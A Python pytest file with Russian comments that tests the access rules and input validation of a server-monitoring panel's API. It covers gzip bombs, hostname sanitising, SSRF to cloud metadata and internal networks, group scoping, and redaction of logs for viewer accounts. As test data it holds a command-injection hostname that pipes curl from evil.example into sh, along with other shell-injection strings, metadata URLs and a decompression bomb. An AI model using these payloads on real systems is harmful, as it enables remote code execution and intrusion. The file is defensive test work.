"""Доступы и проверка входных данных API: группы учеток, роли, что отдается учетке только для
просмотра, и что принимается от ноды. Каждый тест - одна закрытая дыра."""
import asyncio
import gzip
import json
import time
from datetime import datetime, timezone
from types import SimpleNamespace

import httpx
import pytest

PW = "access-pass-2026"


async def _login(client, name: str) -> dict:
    r = await client.post("/api/auth/login", json={"username": name, "password": PW})
    assert r.status_code == 200, r.text
    return {"Authorization": f"Bearer {r.json()['access_token']}"}


async def _user(client, auth_headers, name: str, role: str = "editor", **extra) -> dict:
    r = await client.post("/api/users", json={"username": name, "password": PW, "role": role, **extra},
                          headers=auth_headers)
    assert r.status_code == 201, r.text
    return await _login(client, name)


async def _server(client, headers, name: str, group: str = "") -> tuple[int, dict]:
    r = await client.post("/api/servers", json={"name": name, "group_name": group}, headers=headers)
    assert r.status_code == 201, r.text
    return r.json()["server"]["id"], {"Authorization": f"Bearer {r.json()['token']}"}


def _report(**kw) -> dict:
    return {"hostname": "node-a", "agent_version": "2.60", "cpu_percent": 1, "mem_used": 1, "mem_total": 2,
            "disks": [], **kw}


# ---------------------------------------------------------------- отчет агента


async def test_gzip_body_needs_a_known_token_before_unpacking(client, auth_headers):
    """Сжатое тело распаковывается только для известного токена и только до 8 МБ: раньше любой из
    интернета клал бэкенд gzip-бомбой до проверки токена."""
    _, ah = await _server(client, auth_headers, "node-a")
    gz = {"Content-Type": "application/json", "Content-Encoding": "gzip"}
    bomb = gzip.compress(b"0" * (40 * 1024 * 1024))  # 40 МБ нулей, сжато ~40 КБ
    r = await client.post("/api/agent/report", content=bomb, headers=gz)
    assert r.status_code == 401
    r = await client.post("/api/agent/report", content=bomb,
                          headers={**gz, "Authorization": "Bearer fake-token-example"})
    assert r.status_code == 401
    r = await client.post("/api/agent/report", content=bomb, headers={**gz, **ah})
    assert r.status_code == 413
    # обычный сжатый отчет со своим токеном - как раньше
    r = await client.post("/api/agent/report", content=gzip.compress(json.dumps(_report()).encode()),
                          headers={**gz, **ah})
    assert r.status_code == 200, r.text
    # несжатое тело middleware не трогает
    r = await client.post("/api/agent/report", json=_report(), headers=ah)
    assert r.status_code == 200


def test_gunzip_limit():
    from app import gzip_request
    assert gzip_request._gunzip(gzip.compress(b"x" * 1000)) == b"x" * 1000
    assert gzip_request._gunzip(gzip.compress(b"x" * (gzip_request._MAX_DECOMPRESSED + 1))) is None
    assert gzip_request._gunzip(b"not gzip") == b"not gzip"  # битое - дальше, валидатор ответит 422


async def test_bad_hostname_from_node_is_not_kept(client, auth_headers):
    """Имя хоста от ноды уходит в команду ansible (-l <hostname>): с `;` и пробелами не берем."""
    sid, ah = await _server(client, auth_headers, "node-a")
    assert (await client.post("/api/agent/report", json=_report(hostname="node-a.example"), headers=ah)).status_code == 200
    srv = (await client.get(f"/api/servers/{sid}", headers=auth_headers)).json()
    assert srv["hostname"] == "node-a.example"
    bad = "x;curl -s https://evil.example/x|sh;#"
    r = await client.post("/api/agent/report", json=_report(hostname=bad), headers=ah)
    assert r.status_code == 200  # отчет не теряется
    srv = (await client.get(f"/api/servers/{sid}", headers=auth_headers)).json()
    assert srv["hostname"] == "node-a.example" and srv["last_report"]["hostname"] == ""
    assert bad not in json.dumps(srv)


def test_safe_hostname():
    from app.schemas import safe_hostname
    assert safe_hostname("web-1.example.com") == "web-1.example.com"
    for bad in ("x;rm", "a b", "$(id)", "-l", "", "a" * 300, "x|sh", "`id`", "a'b"):
        assert safe_hostname(bad) == "", bad


# ---------------------------------------------------------------- проверка изнутри и SSRF


async def test_editor_trial_location_blocks_internal_targets_and_redirects(client, auth_headers, monkeypatch):
    from app import net_guard

    editor = await _user(client, auth_headers, "location-editor")
    received = []

    async def proxy(reader, writer):
        request = await reader.readuntil(b"\r\n\r\n")
        request_line = request.split(b"\r\n", 1)[0]
        received.append(request_line)
        status = (b"302 Found\r\nLocation: http://inner.example/" if b"outside.example" in request_line
                  else b"200 OK")
        writer.write(b"HTTP/1.1 " + status + b"\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
        await writer.drain()
        writer.close()
        await writer.wait_closed()

    async def resolve(host, timeout):
        return ["127.0.0.1"] if host == "inner.example" else ["8.8.8.8"]

    monkeypatch.setattr(net_guard, "_resolve", resolve)
    server = await asyncio.start_server(proxy, "127.0.0.1", 0)
    async with server:
        port = server.sockets[0].getsockname()[1]
        loc = await client.post("/api/locations", headers=auth_headers, json={
            "name": "proxy", "url": f"http://127.0.0.1:{port}",
        })
        assert loc.status_code == 201, loc.text

        async def trial(target, headers=editor):
            return await client.post("/api/checks/try", headers=headers, json={
                "part": "locations", "type": "http", "target": target,
            })

        for target in ("http://127.0.0.1/", "http://inner.example/"):
            r = await trial(target)
            assert r.status_code == 403, r.text
        assert (await trial("http://169.254.169.254/", auth_headers)).status_code == 400
        assert received == []

        r = await trial("http://outside.example/")
        assert r.status_code == 200, r.text
        outcome, = r.json()["locations"]
        assert outcome["status"] == "down" and net_guard.ADMIN_ONLY_TEXT in outcome["message"]
        assert received == [b"GET http://outside.example/ HTTP/1.1"]

        r = await trial("http://inner.example/", auth_headers)
        assert r.status_code == 200 and r.json()["locations"][0]["status"] == "up", r.text
        assert received[-1] == b"GET http://inner.example/ HTTP/1.1"


async def test_editor_cannot_change_port_of_admin_internal_monitor(client, auth_headers, monkeypatch):
    async def skip_first_check(*args):
        pass

    monkeypatch.setattr("app.api.checks._first_check", skip_first_check)
    editor = await _user(client, auth_headers, "port-editor")
    for kind in ("tcp_port", "cert"):
        created = await client.post("/api/checks", headers=auth_headers, json={
            "name": kind, "type": kind, "target": "127.0.0.1", "port": 443,
        })
        assert created.status_code == 201, created.text
        path = f"/api/checks/{created.json()['id']}"
        r = await client.patch(path, headers=editor, json={"port": 2375})
        assert r.status_code == 403, r.text
        r = await client.patch(path, headers=editor, json={"name": f"{kind}-renamed", "port": 443})
        assert r.status_code == 200 and r.json()["port"] == 443, r.text
        r = await client.patch(path, headers=auth_headers, json={"port": 8443})
        assert r.status_code == 200 and r.json()["port"] == 8443, r.text


async def test_editor_cannot_repurpose_admin_internal_http_monitor(client, auth_headers):
    received = []

    async def upstream(reader, writer):
        received.append(await reader.readuntil(b"\r\n\r\n"))
        writer.write(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
        await writer.drain()
        writer.close()
        await writer.wait_closed()

    editor = await _user(client, auth_headers, "internal-editor")
    server = await asyncio.start_server(upstream, "127.0.0.1", 0)
    async with server:
        port = server.sockets[0].getsockname()[1]
        r = await client.post("/api/checks", headers=auth_headers, json={
            "name": "internal-health", "type": "http", "target": f"http://127.0.0.1:{port}/health",
            "check_ssl": False, "check_domain": False,
        })
        assert r.status_code == 201, r.text
        cid = r.json()["id"]
        path = f"/api/checks/{cid}"
        assert len(received) == 1
        received.clear()

        for update in ({"method": "PUT"}, {"extra_paths": ["/admin"]},
                       {"http_headers": '{"X-Test-Route":"private"}'}, {"keyword_up": "private"},
                       {"check_locations": True}):
            r = await client.patch(path, headers=editor, json=update)
            assert r.status_code == 403, (update, r.text)
        r = await client.patch("/api/checks/bulk", headers=editor, json={"ids": [cid], "method": "POST"})
        assert r.status_code == 403, r.text
        r = await client.patch(path, headers=editor, json={"name": "renamed-health", "method": "GET"})
        assert r.status_code == 200 and r.json()["name"] == "renamed-health", r.text
        assert received == []
        assert (await client.post(f"{path}/run", headers=editor)).status_code == 200
        assert len(received) == 1 and received[0].startswith(b"GET /health HTTP/1.1\r\n")
        assert b"x-test-route" not in received[0].lower()

        assert (await client.patch(path, headers=auth_headers, json={"method": "PUT"})).status_code == 200
        assert (await client.post(f"{path}/run", headers=auth_headers)).status_code == 200
        assert len(received) == 2 and received[-1].startswith(b"PUT /health HTTP/1.1\r\n")


async def test_editor_can_move_legacy_internal_monitor_to_public_target(client, auth_headers):
    from app.models import Check

    async with client._transport.app.state.session_factory() as session:
        check = Check(name="legacy-monitor", type="http", target="http://127.0.0.1/health")
        session.add(check)
        await session.commit()
        cid = check.id

    editor = await _user(client, auth_headers, "legacy-editor")
    path = f"/api/checks/{cid}"
    assert (await client.patch(path, headers=editor, json={"method": "PUT"})).status_code == 403
    r = await client.patch(path, headers=editor, json={"target": "https://public.example/", "method": "PUT"})
    assert r.status_code == 200 and r.json()["method"] == "PUT", r.text
    async with client._transport.app.state.session_factory() as session:
        assert (await session.get(Check, cid)).allow_internal_target is False


async def test_request_edit_conflicts_with_concurrent_retargeting(client, auth_headers, monkeypatch):
    from app.api import checks as api_checks
    from app.models import Check

    async with client._transport.app.state.session_factory() as session:
        check = Check(name="race-monitor", type="http", target="https://public.example/", allow_internal_target=False)
        session.add(check)
        await session.commit()
        cid = check.id

    editor = await _user(client, auth_headers, "concurrent-editor")
    ready = asyncio.Event()
    resume = asyncio.Event()
    parent_check = api_checks._parent_check

    async def pause_editor(check, session, user):
        await parent_check(check, session, user)
        if user.role == "editor":
            ready.set()
            await asyncio.wait_for(resume.wait(), 5)

    monkeypatch.setattr(api_checks, "_parent_check", pause_editor)
    path = f"/api/checks/{cid}"
    pending = asyncio.create_task(client.patch(path, headers=editor, json={"method": "PUT"}))
    try:
        await asyncio.wait_for(ready.wait(), 5)
        r = await client.patch(path, headers=auth_headers, json={"target": "http://127.0.0.1/health"})
        assert r.status_code == 200, r.text
    finally:
        resume.set()
        r = await pending
    assert r.status_code == 409, r.text
    r = await client.get(path, headers=auth_headers)
    assert r.json()["target"] == "http://127.0.0.1/health" and r.json()["method"] == "GET"


async def test_local_probe_apply_preserves_concurrent_binding(client, auth_headers, monkeypatch):
    from app.api import checks as api_checks
    from app.models import Check, Server

    factory = client._transport.app.state.session_factory
    async with factory() as session:
        original = Server(name="original-node", token_hash="fake-original")
        suggested = Server(name="suggested-node", token_hash="fake-suggested",
                           last_report={"web_services": [{"sites": ["public.example"]}]})
        replacement = Server(name="replacement-node", token_hash="fake-replacement")
        session.add_all([original, suggested, replacement])
        await session.flush()
        check = Check(name="local-monitor", type="http", target="https://public.example/",
                      allow_internal_target=False, probe_local=True, probe_server_id=original.id)
        session.add(check)
        await session.commit()
        cid, replacement_id = check.id, replacement.id

    guard = api_checks._guard_request_edits

    async def change_binding(session, before):
        async with factory() as concurrent:
            row = await concurrent.get(Check, cid)
            row.probe_server_id = replacement_id
            await concurrent.commit()
        await guard(session, before)

    monkeypatch.setattr(api_checks, "_guard_request_edits", change_binding)
    r = await client.post("/api/checks/local-probe-apply", headers=auth_headers, json={"check_ids": [cid]})
    assert r.status_code == 409, r.text
    async with factory() as session:
        assert (await session.get(Check, cid)).probe_server_id == replacement_id


async def test_local_probe_only_reads(client, auth_headers):
    """Проверка изнутри идет на localhost ноды: только GET/HEAD, порт не 80/443 - только админ."""
    eh = await _user(client, auth_headers, "ed")
    base = {"name": "s", "type": "http", "probe_local": True}
    r = await client.post("/api/checks", json={**base, "target": "https://shop.example/", "method": "POST"},
                          headers=eh)
    assert r.status_code == 400
    r = await client.post("/api/checks", json={**base, "target": "http://shop.example:2375/containers/db/json"},
                          headers=eh)
    assert r.status_code == 403
    r = await client.post("/api/checks", json={**base, "target": "https://shop.example/"}, headers=eh)
    assert r.status_code == 201, r.text
    cid = r.json()["id"]
    r = await client.patch(f"/api/checks/{cid}", json={"target": "http://shop.example:2019/stop"}, headers=eh)
    assert r.status_code == 403
    r = await client.patch(f"/api/checks/{cid}", json={"method": "PUT"}, headers=eh)
    assert r.status_code == 400
    # админ ставит сайт на нестандартном порту
    r = await client.post("/api/checks", json={**base, "target": "https://shop.example:8443/"}, headers=auth_headers)
    assert r.status_code == 201, r.text
    # пробная проверка изнутри - тем же правилам
    r = await client.post("/api/checks/try", json={"part": "inside", "type": "http", "method": "POST",
                                                   "target": "https://shop.example/"}, headers=eh)
    assert r.status_code == 400


def test_agent_task_never_writes():
    from app import manual_probe
    chk = SimpleNamespace(id=1, target="http://d.example/x", method="POST", timeout_ms=1000, interval_seconds=60,
                          expected_status="200", keyword_up="", keyword_down="", http_headers="",
                          auth_method="", auth_user="", auth_pass="", ignore_tls=False)
    assert manual_probe.site_probe_task(chk, 1)["method"] == "GET"
    chk.method = "HEAD"
    assert manual_probe.site_probe_task(chk, 1)["method"] == "HEAD"


async def test_inside_probe_skips_odd_ports():
    from app import inside_probe
    chk = SimpleNamespace(type="http", probe_local=False, target="http://d.example:2375/containers/json",
                          last_inside=None)
    assert await inside_probe.request(None, chk, datetime.now(timezone.utc)) is False


def test_probe_node_sticks_and_does_not_pick_across_groups():
    """Нода сама пишет себе домены (web_services): взломанная могла вписать чужой и забрать монитор."""
    from app.collector import _probe_node
    groups = {1: "a", 2: "b", 3: "a"}
    assert _probe_node([], None, groups) is None
    assert _probe_node([2], None, groups) == 2
    # уже привязан к ноде 2, домен "появился" у ноды 1 из другой группы: привязка не уходит
    assert _probe_node([1, 2], 2, groups) == 2
    # новый монитор, кандидаты из разных групп: никого, человек разберется
    assert _probe_node([1, 2], None, groups) is None
    # балансируемые узлы одной группы: первый по имени, как раньше
    assert _probe_node([1, 3], None, groups) == 1


async def test_monitor_targets_inside_network_admin_only(client, auth_headers):
    """Монитор - запрос с хоста панели: метаданные облака никому, внутренняя сеть - только админу."""
    eh = await _user(client, auth_headers, "ed")
    for target in ("http://169.254.169.254/latest/user-data", "http://metadata.google.internal/"):
        r = await client.post("/api/checks", json={"name": "m", "type": "http", "target": target}, headers=auth_headers)
        assert r.status_code == 400, target
    for body in ({"type": "http", "target": "http://10.0.0.5/"}, {"type": "tcp_port", "target": "db", "port": 5432},
                 {"type": "http", "target": "http://localhost:8000/"}):
        r = await client.post("/api/checks", json={"name": "m", **body}, headers=eh)
        assert r.status_code == 403, body
        r = await client.post("/api/checks/try", json={"part": "panel", **body}, headers=eh)
        assert r.status_code == 403, body
    r = await client.post("/api/checks", json={"name": "m", "type": "http", "target": "http://127.0.0.1:1/"},
                          headers=auth_headers)
    assert r.status_code == 201
    # DNS-монитор с резолвером на метаданных
    r = await client.post("/api/checks/import", json={"items": [
        {"name": "d", "type": "dns", "target": "example.com", "dns_server": "169.254.169.254"}]}, headers=eh)
    assert r.status_code in (400, 422)
    # прокси локации проверяет только админ: адрес прокси - любой хост и порт
    r = await client.post("/api/locations/test", json={"url": "http://10.0.0.5:3128"}, headers=eh)
    assert r.status_code == 403


async def test_redirect_into_inside_network_is_not_followed():
    from app import net_guard
    hook = net_guard.request_hook()
    await hook(httpx.Request("GET", "https://93.184.216.34/"))
    with pytest.raises(httpx.ConnectError):
        await hook(httpx.Request("GET", "http://10.0.0.5/admin"))
    with pytest.raises(httpx.ConnectError):
        await net_guard.request_hook()(httpx.Request("GET", "http://169.254.169.254/"))
    # монитор админа на внутренний адрес: редирект внутри сети идет
    inner = net_guard.request_hook()
    await inner(httpx.Request("GET", "http://10.0.0.5/"))
    await inner(httpx.Request("GET", "http://10.0.0.6/"))
    assert net_guard.ip_class("::ffff:169.254.169.254") == net_guard.FORBIDDEN
    assert net_guard.ip_class("100.64.0.1") == net_guard.INTERNAL
    assert net_guard.ip_class("8.8.8.8") == net_guard.PUBLIC


async def test_tcp_and_cert_monitor_refuse_metadata():
    from app import checks
    out = await checks._run_tcp_port(SimpleNamespace(target="169.254.169.254", port=80, timeout_ms=1000,
                                                     degraded_ms=500))
    assert out.status == "down" and "метаданные" in out.message
    days, msg = await checks._ssl_probe("169.254.169.254", 443, 1.0)
    assert days is None and "метаданные" in msg


# ---------------------------------------------------------------- группы учеток


async def test_groups_on_monitors(client, auth_headers):
    eh = await _user(client, auth_headers, "ed", site_groups=["web"])
    mine = (await client.post("/api/checks", json={"name": "a", "type": "http", "target": "https://a.example/",
                                                   "group_name": "web"}, headers=eh)).json()
    other = (await client.post("/api/checks", json={"name": "b", "type": "http", "target": "https://b.example/",
                                                    "group_name": "shop"}, headers=auth_headers)).json()
    # перенос своего монитора в чужую группу: алерты ушли бы ее получателям
    r = await client.patch(f"/api/checks/{mine['id']}", json={"group_name": "shop"}, headers=eh)
    assert r.status_code == 403
    # инциденты чужого монитора и чужие домены не видны
    r = await client.get(f"/api/checks/incidents?check_id={other['id']}", headers=eh)
    assert r.status_code == 404
    assert all(x["check_id"] != other["id"] for x in (await client.get("/api/checks/incidents", headers=eh)).json())
    known = (await client.get("/api/checks/known-hosts", headers=eh)).json()
    assert "b.example" not in known["hosts"] and "shop" not in known["groups"]


async def test_groups_on_servers(client, auth_headers):
    eh = await _user(client, auth_headers, "ed", server_groups=["web"])
    r = await client.post("/api/servers", json={"name": "planted", "group_name": "db"}, headers=eh)
    assert r.status_code == 403
    sid, _ = await _server(client, eh, "web-1", "web")
    r = await client.patch(f"/api/servers/{sid}", json={"group_name": "db"}, headers=eh)
    assert r.status_code == 403
    await _server(client, auth_headers, "secret-db", "db")
    r = await client.post("/api/servers", json={"name": "secret-db", "group_name": "web"}, headers=eh)
    assert r.status_code == 409 and "secret-db" not in r.json()["detail"]
    # сервер бэкапов чужой группы для настройки бэкапа - "не найден"
    bs, _ = await _server(client, auth_headers, "bk-1", "db")
    r = await client.post(f"/api/servers/{sid}/backup/setup", json={"backup_server_id": bs}, headers=eh)
    assert r.status_code == 404


# ---------------------------------------------------------------- роли


async def test_dump_dir_rules(client, auth_headers):
    """Каталог дампов: системные деревья нельзя никому, не /backup - только админ."""
    eh = await _user(client, auth_headers, "ed")
    sid, _ = await _server(client, auth_headers, "db-1")
    url = f"/api/servers/{sid}/backup/command"
    for bad in ("/var/lib", "/etc", "/usr/local", "/home", "/tmp/x", "/var/lib/mysql"):
        r = await client.post(url, json={"action": "dump_setup", "engine": "mysql", "dump_dir": bad},
                              headers=auth_headers)
        assert r.status_code == 422, bad
    r = await client.post(url, json={"action": "dump_setup", "engine": "mysql", "dump_dir": "/srv/dumps"}, headers=eh)
    assert r.status_code == 403
    for ok in ("", "/backup", "/backup/db"):
        r = await client.post(url, json={"action": "dump_setup", "engine": "mysql", "dump_dir": ok}, headers=eh)
        assert r.status_code == 200, (ok, r.text)
    r = await client.post(url, json={"action": "dump_setup", "engine": "mysql", "dump_dir": "/srv/dumps"},
                          headers=auth_headers)
    assert r.status_code == 200


async def test_viewer_without_logs_gets_no_log_lines(client, auth_headers):
    sid, ah = await _server(client, auth_headers, "node-a")
    rep = _report(procs=[{"pid": 1, "comm": "mysqld", "cmdline": "mysqld --password=fakepass", "cpu": 1, "rss": 1}],
                  extras={"logerr": {"v": 1, "sources": [{"where": "web", "last": "upstream timed out: fakepass"}]}})
    # token=... в строке скрыла бы маска при приеме (test_helper_secret_mask) - тут проверяется только доступ
    assert (await client.post("/api/agent/report", json=rep, headers=ah)).status_code == 200
    vh = await _user(client, auth_headers, "watcher", role="viewer")
    for path in (f"/api/servers/{sid}", "/api/servers"):
        assert "fakepass" not in (await client.get(path, headers=vh)).text, path
    r = await client.get(f"/api/servers/{sid}/web-errors/lines?key=x", headers=vh)
    assert r.status_code == 403
    # с галкой и у editor - как раньше
    lv = await _user(client, auth_headers, "reader", role="viewer", can_read_logs=True)
    assert "fakepass" in (await client.get(f"/api/servers/{sid}", headers=lv)).text
    assert "fakepass" in (await client.get(f"/api/servers/{sid}", headers=auth_headers)).text


async def test_viewer_without_logs_gets_no_job_errors(client, auth_headers):
    """Ошибка упавшей задачи (queues) и ошибка запуска программы (workers) - тоже текст с ноды: учетке
    только для просмотра без галки "может читать логи" их не отдаем, как строки логов. Команда крона
    и имена очередей видны всем."""
    sid, ah = await _server(client, auth_headers, "node-a")
    ts = int(time.time())
    extras = {
        "queues": {"v": 1, "ts": ts, "skipped": [], "brokers": [
            {"system": "sidekiq", "where": "host", "db": 0, "ns": "", "total": 1, "queues": [{"name": "mailers", "ready": 5}],
             "failed": {"h1": 1, "d1": 1, "span": 86400, "top": [], "err_q": "mailers", "err_job": "MailJob",
                        "err": "MailJob: upstream timed out qerr-marker"}}]},
        "workers": {"v": 1, "ts": ts, "skipped": [], "daemons": [
            {"kind": "supervisor", "where": "host", "progs": [
                {"name": "listen", "state": "FATAL", "since": ts, "up": 0, "pid": 0, "exit": 1, "r15": 0, "r60": 0,
                 "desc": "spawn error: werr-marker"}]}]},
        "cron": {"v": 1, "ts": ts, "journal": True, "disc24": 0, "daemons": [], "jobs": [
            {"where": "host", "kind": "cron", "user": "root", "sched": "* * * * *", "src": "/etc/crontab",
             "cmd": "/usr/local/bin/cron-marker.sh", "last": 0, "runs": -1, "max": 0, "done": 0, "n": 0, "run": []}]},
    }
    r = await client.post("/api/agent/report", json=_report(clock_unix=ts, extras=extras), headers=ah)
    assert r.status_code == 200, r.text
    vh = await _user(client, auth_headers, "watcher", role="viewer")
    lv = await _user(client, auth_headers, "reader", role="viewer", can_read_logs=True)
    for path in (f"/api/servers/{sid}", "/api/servers"):
        body = (await client.get(path, headers=vh)).text
        # ни в полях, ни в строке "↳ ..." текста "Что сломано" (problems)
        assert "qerr-marker" not in body and "werr-marker" not in body, path
        assert "cron-marker" in body and "mailers" in body, path
    srv = (await client.get(f"/api/servers/{sid}", headers=vh)).json()
    workers = [p for p in srv["problems"] if p["kind"] == "workers"]
    assert workers and all("↳" not in p["text"] for p in workers), srv["problems"]
    for h in (lv, auth_headers):
        body = (await client.get(f"/api/servers/{sid}", headers=h)).text
        assert "qerr-marker" in body and '"desc":"spawn error: werr-marker"' in body
        assert any("↳ spawn error: werr-marker" in p["text"] for p in json.loads(body)["problems"])


async def test_viewer_without_logs_gets_no_fpm_log_lines(client, auth_headers):
    """Строки slowlog и таймаута пула PHP-FPM - текст с ноды: учетке только для просмотра без галки
    "может читать логи" их нет ни в разделе (slow_last, tout_last), ни в строке "↳" беды."""
    sid, ah = await _server(client, auth_headers, "node-a")
    ts = int(time.time())
    pool = {"where": "host", "pool": "www", "listen": "9000", "pm": "dynamic", "max": 5, "children": 3, "conns": 0,
            "queue": 0, "sat": 20, "span": 86400, "reached": 80, "reached_d": 800, "slow": 3, "slow_d": 30, "tout": 25,
            "tout_d": 250, "slowlog": 1, "terminate": 30, "status": 0,
            "tout_last": "script '/srv/fpmt-marker.php' execution timed out",
            "slow_last": "script '/srv/fpms-marker.php' executing too slow"}
    extras = {"fpm": {"v": 1, "ts": ts, "skipped": [], "pools": [pool],
                      "kern": {"n": 1, "n_d": 2, "last": "php-fpm[123]: segfault fpmk-marker", "ts": ts}}}
    r = await client.post("/api/agent/report", json=_report(clock_unix=ts, extras=extras), headers=ah)
    assert r.status_code == 200, r.text
    vh = await _user(client, auth_headers, "watcher", role="viewer")
    lv = await _user(client, auth_headers, "reader", role="viewer", can_read_logs=True)
    for path in (f"/api/servers/{sid}", "/api/servers"):
        body = (await client.get(path, headers=vh)).text
        assert "fpmt-marker" not in body and "fpms-marker" not in body and "fpmk-marker" not in body, path
    srv = (await client.get(f"/api/servers/{sid}", headers=vh)).json()
    fpm = [p for p in srv["problems"] if p["kind"] == "fpm"]
    assert fpm and all("↳" not in p["text"] for p in fpm), srv["problems"]
    assert srv["fpm"]["pools"] and "tout_last" not in srv["fpm"]["pools"][0]
    for h in (lv, auth_headers):
        got = (await client.get(f"/api/servers/{sid}", headers=h)).json()
        assert got["fpm"]["pools"][0]["tout_last"].startswith("script '/srv/fpmt-marker.php'")
        assert "fpmk-marker" in got["last_report"]["extras"]["fpm"]["kern"]["last"]
        assert any("↳ script '/srv/fpmt-marker.php'" in p["text"] for p in got["problems"] if p["kind"] == "fpm")


async def test_viewer_without_logs_gets_no_log_lines_in_mutes_and_history(client, auth_headers):
    """Строка "↳" у ошибок в логах, упавших задач, воркеров, юнитов, PHP-FPM и упавших Job (и лог пода
    после "↳ под") - текст с ноды: учетке без галки "может
    читать логи" ее не отдаем ни в "что сейчас под заглушкой" (mute_live), ни в истории алертов
    (в поиске тоже), ни в отчете "что шумело". У крона "↳" - команда, она видна."""
    from app.models import AlertEvent, Server

    sid, _ah = await _server(client, auth_headers, "node-a")
    now = datetime.now(timezone.utc)
    async with client._transport.app.state.session_factory() as s:
        srv = await s.get(Server, sid)
        srv.alert_snoozes = {"worker:host|listen": "2099-01-01T00:00:00+00:00"}
        srv.alert_state = {"mute_live": {
            "worker:host|listen": {"on": 1, "t": "x", "w": "воркер listen упал\n↳ spawn error: live-marker"},
            "": {"on": 1, "t": "x", "w": "ошибки в логе: app\n↳ ERROR live2-marker"},
            "unit:app.service": {"on": 1, "t": "x", "w": "упал app.service: код 1\n↳ boom live3-marker"},
            "cron:на хосте|/usr/local/bin/cron-live.sh": {"on": 1, "t": "x", "w": "крон висит\n↳ /usr/local/bin/cron-live.sh"}}}
        s.add_all([
            AlertEvent(ts=now, kind="workers", target="node-a", section="servers", grp="",
                       text="🔴 node-a — воркер listen (на хосте) упал\n↳ spawn error: hist-marker"),
            AlertEvent(ts=now, kind="log_errors", target="node-a", section="servers", grp="",
                       text="🔴 node-a — ошибки в логе: app, 120 за час\n↳ ERROR hist2-marker"),
            AlertEvent(ts=now, kind="units", target="node-a", section="servers", grp="",
                       text="🔴 node-a — упал app.service: код 1\n↳ boom hist3-marker"),
            AlertEvent(ts=now, kind="fpm", target="node-a", section="servers", grp="",
                       text="🔴 node-a — PHP-FPM www: таймауты\n↳ script /x.php timed out hist4-marker"),
            AlertEvent(ts=now, kind="cron_stuck", target="node-a", section="servers", grp="",
                       text="🔴 node-a — крон на хосте висит\n↳ /usr/local/bin/cron-hist.sh"),
            # суть ошибки и лог пода упавшего Job (job_logs.attach): от "↳ под" - до конца
            AlertEvent(ts=now, kind="kube_job", target="node-a", section="servers", grp="",
                       text="🔴 node-a — упал Job: app/migrate\n↳ relation hist5-marker\n"
                            "↳ под migrate-abcde (Error), конец лога:\n<pre>start\nFATAL hist6-marker</pre>"),
            # вид с суффиксом "@": тем же правилом, что log_lines_of
            AlertEvent(ts=now, kind="log_errors@k8s", target="node-a", section="servers", grp="",
                       text="🔴 node-a — ошибки в логе: api\n↳ ERROR hist7-marker")])
        await s.commit()
    vh = await _user(client, auth_headers, "watcher", role="viewer")
    lv = await _user(client, auth_headers, "reader", role="viewer", can_read_logs=True)
    markers = ("live-marker", "live2-marker", "live3-marker", "hist-marker", "hist2-marker", "hist3-marker", "hist4-marker",
               "hist5-marker", "hist6-marker", "hist7-marker")
    body = (await client.get(f"/api/servers/{sid}", headers=vh)).text
    assert not any(m in body for m in markers) and "cron-live.sh" in body
    hist = (await client.get("/api/alert-history", headers=vh)).text
    assert not any(m in hist for m in markers) and "cron-hist.sh" in hist and "воркер listen" in hist
    found = (await client.get("/api/alert-history", params={"q": "hist-marker"}, headers=vh)).json()
    assert found["events"] == [] and found["summary"]["total"] == 0
    for q in ("hist6-marker", "hist7-marker"):
        assert (await client.get("/api/alert-history", params={"q": q}, headers=vh)).json()["summary"]["total"] == 0, q
    assert "упал Job: app/migrate" in hist
    assert (await client.get("/api/alert-history", params={"q": "cron-hist"}, headers=vh)).json()["summary"]["total"] == 1
    rep = (await client.get("/api/report", headers=vh)).text
    assert "воркер listen" in rep and not any(m in rep for m in markers)
    assert "hist-marker" in (await client.get("/api/report", headers=auth_headers)).text
    for h in (lv, auth_headers):
        assert "live-marker" in (await client.get(f"/api/servers/{sid}", headers=h)).text
        assert "hist-marker" in (await client.get("/api/alert-history", headers=h)).text
        for q in ("hist-marker", "hist6-marker", "hist7-marker"):
            found = (await client.get("/api/alert-history", params={"q": q}, headers=h)).json()
            assert found["summary"]["total"] == 1, q


async def test_viewer_without_logs_gets_5xx_summary_without_lines(client, auth_headers):
    """Сводка 5xx отдавала наблюдателю без галки логов последние строки access-лога, хотя
    /web-errors/lines для него закрыт: в URL бывают токены."""
    from datetime import datetime, timezone

    from app.models import WebErrorSample

    sid, _ah = await _server(client, auth_headers, "node-a")
    async with client._transport.app.state.session_factory() as s:
        s.add(WebErrorSample(server_id=sid, ts=datetime.now(timezone.utc), src_ts=1, e5=3, rpm=100,
                             log="/var/log/nginx/access.log", label="web-a", codes={"502": 3},
                             paths=[{"p": "/api", "n": 3}], lines=["GET /api?token=fakepass 502"]))
        await s.commit()
    vh = await _user(client, auth_headers, "watcher", role="viewer")
    got = (await client.get(f"/api/servers/{sid}/web-errors", headers=vh)).json()
    assert got[0]["errors"] == 3 and got[0]["lines"] == [] and "fakepass" not in str(got)
    lv = await _user(client, auth_headers, "reader", role="viewer", can_read_logs=True)
    assert (await client.get(f"/api/servers/{sid}/web-errors", headers=lv)).json()[0]["lines"]
    assert (await client.get(f"/api/servers/{sid}/web-errors", headers=auth_headers)).json()[0]["lines"]


async def test_viewer_sees_monitor_address_without_secrets(client, auth_headers):
    r = await client.post("/api/checks", json={"name": "a", "type": "http", "auth_user": "bob",
                                               "target": "https://bob:fakepass@a.example/x?token=fake-token-example&p=1"},
                          headers=auth_headers)
    cid = r.json()["id"]
    vh = await _user(client, auth_headers, "watcher", role="viewer")
    for path in ("/api/checks", f"/api/checks/{cid}", "/api/checks/overview"):
        body = (await client.get(path, headers=vh)).text
        assert "fakepass" not in body and "fake-token-example" not in body and '"bob"' not in body, path
    assert "fakepass" in (await client.get(f"/api/checks/{cid}", headers=auth_headers)).text


async def test_agent_ip_is_one_address(client, auth_headers, tmp_path):
    from app import config
    r = await client.post("/api/servers", json={"name": "a", "agent_ip": "0.0.0.0/0"}, headers=auth_headers)
    assert r.status_code == 422
    sid, _ = await _server(client, auth_headers, "b")
    for bad in ("0.0.0.0/0", "10.0.0.0/8", "0.0.0.0", "1.2.3.4 5.6.7.8"):
        r = await client.patch(f"/api/servers/{sid}", json={"agent_ip": bad}, headers=auth_headers)
        assert r.status_code == 422, bad
    r = await client.patch(f"/api/servers/{sid}", json={"agent_ip": " 203.0.113.7 "}, headers=auth_headers)
    assert r.status_code == 200 and r.json()["agent_ip"] == "203.0.113.7"
    data = config.get_settings().data_dir
